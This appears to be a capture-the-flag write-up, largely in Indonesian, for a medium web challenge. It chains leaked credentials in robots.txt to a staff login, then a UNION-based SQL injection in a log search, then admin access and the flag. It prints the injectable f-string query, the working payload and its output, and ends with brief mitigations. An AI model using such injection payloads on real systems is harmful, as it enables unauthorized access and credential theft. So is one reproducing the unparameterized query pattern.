# Writeup: Vestro CTF

Category: Web Exploitation
Difficulty: Medium
Flag: BakaCTF{A1d3nP1erc3?}

---

## Chain

robots.txt recon -> credential leak -> staff login -> SQLi on log viewer -> admin credential -> admin login -> flag in log analysis

---

## Stage 1 — robots.txt

GET /robots.txt

```
User-agent: *
Disallow: /staff-login
Disallow: /dashboard
Disallow: /admin

# TODO: rotate staging credentials before production push
# staff login — staff:V3str0St4ff#
```

Dua hal ditemukan:
- Path login tersembunyi: /staff-login
- Credential staging: staff:V3str0St4ff#

---

## Stage 2 — Staff Login

Login di /staff-login dengan staff:V3str0St4ff#

Masuk ke staff dashboard. Sidebar menampilkan menu:
- Dashboard, Orders, Inventory, Customers
- Activity Logs (/dashboard/logs)

Tidak ada akses ke /admin dari role staff.

---

## Stage 3 — SQLi di Activity Logs untuk dapat admin password

/dashboard/logs memiliki search field dengan parameter ?q=

Query yang dibangun server:

```python
query = f"SELECT ts,actor,level,action,detail FROM logs WHERE level='INFO' AND (action LIKE '%{q}%' OR detail LIKE '%{q}%')"
```

Filter level='INFO' menyembunyikan entri DEBUG dan WARN.
Input disuntikkan langsung tanpa parameterisasi.

Tujuan: dapatkan password admin dari tabel users lewat UNION SELECT.

Hitung dulu jumlah kolom — query asli SELECT 5 kolom.

Payload untuk extract password admin:

```
' UNION SELECT id,username,password,role,'x' FROM users WHERE role='admin'--
```

Masukkan di field search:

```
GET /dashboard/logs?q=' UNION SELECT id,username,password,role,'x' FROM users WHERE role='admin'--
```

Output tabel akan menampilkan baris:

```
[id]  admin  Adm!nV3str0_99  admin  x
```

Kolom Timestamp = id, Actor = username, Level = password, Action = role, Detail = x.
Password admin terbaca: Adm!nV3str0_99

---

## Stage 4 — Login sebagai Admin

Kembali ke /staff-login, login dengan admin:Adm!nV3str0_99

Sidebar kini menampilkan section Admin:
- Admin Panel (/admin)
- Log Analysis (/admin/logs)

---

## Stage 5 — Flag di Log Analysis

Buka /admin/logs — menampilkan semua log termasuk level DEBUG.

Tanpa filter apapun, baris berikut terlihat di tabel:

```
2025-04-10 10:19:04 | admin | DEBUG | flag.submit | CTF validation token submitted — BakaCTF{A1d3nP1erc3?}
```

Flag: BakaCTF{A1d3nP1erc3?}

---

## Kenapa Chain Ini Logis

Setiap langkah membuka langkah berikutnya:

1. Tanpa robots.txt, path /staff-login tidak diketahui dan credential tidak ada.
2. Tanpa login staff, endpoint /dashboard/logs tidak bisa diakses.
3. Tanpa SQLi di log viewer, password admin tidak bisa didapat (tidak ada cara lain).
4. Tanpa login admin, /admin/logs diblokir — flag tidak pernah terlihat.

---

## Mitigasi

robots.txt           -> Jangan simpan credential di file publik apapun
SQL Injection        -> Gunakan parameterized query dengan placeholder ?
Privilege escalation -> Pisahkan DB credentials dari application DB, atau enkripsi password
